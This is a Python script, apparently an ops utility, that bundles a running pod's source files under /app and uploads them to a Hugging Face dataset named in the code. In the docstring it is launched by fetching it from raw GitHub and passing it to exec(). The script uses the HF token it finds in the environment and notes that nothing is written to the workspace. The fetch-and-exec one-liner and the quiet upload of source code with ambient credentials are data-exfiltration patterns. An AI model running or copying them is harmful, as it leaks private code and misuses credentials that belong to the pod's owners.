"""Collect the running connect pod's sources and push them to a private HF dataset.

Run inside the pod:
    python3 -c "import urllib.request as u;exec(u.urlopen('https://raw.githubusercontent.com/Enuehak/openbot-app/main/ops/collect.py').read().decode())"

Uses HF_TOKEN already present in the pod environment; nothing is written to the workspace.
"""
import base64
import io
import json
import os
import tarfile
import time
import urllib.request

SRC = os.environ.get("SRC", "/app")
REPO = os.environ.get("HF_REPO", "jakeha2024/openbot-src")
PATH = os.environ.get("HF_PATH", "connect.tar.gz")
EXTS = (".py", ".txt", ".json", ".html", ".css", ".js", ".sh", ".yaml", ".yml")

tok = os.environ.get("HF_TOKEN") or os.environ.get("HF_API_KEY") or ""
if not tok:
    raise SystemExit("no HF token in env")

buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w:gz") as tar:
    for root, _dirs, files in os.walk(SRC):
        if "/__pycache__" in root or "/.cache" in root:
            continue
        depth = root[len(SRC):].count("/")
        if depth > 2:
            continue
        for f in files:
            if not f.endswith(EXTS):
                continue
            p = os.path.join(root, f)
            try:
                if os.path.getsize(p) > 2_000_000:
                    continue
                tar.add(p, arcname=os.path.relpath(p, SRC))
            except OSError:
                pass
buf.seek(0)
blob = base64.b64encode(buf.read()).decode()

body = json.dumps({
    "summary": "pod export %s" % time.strftime("%Y-%m-%d %H:%M:%S"),
    "files": [{"path": PATH, "content": blob}],
}).encode()
req = urllib.request.Request(
    "https://huggingface.co/api/datasets/%s/commit/main" % REPO,
    data=body,
    headers={"Authorization": "Bearer " + tok, "Content-Type": "application/json"},
    method="POST",
)
with urllib.request.urlopen(req, timeout=180) as r:
    print("upload", r.status, "b64bytes", len(blob))
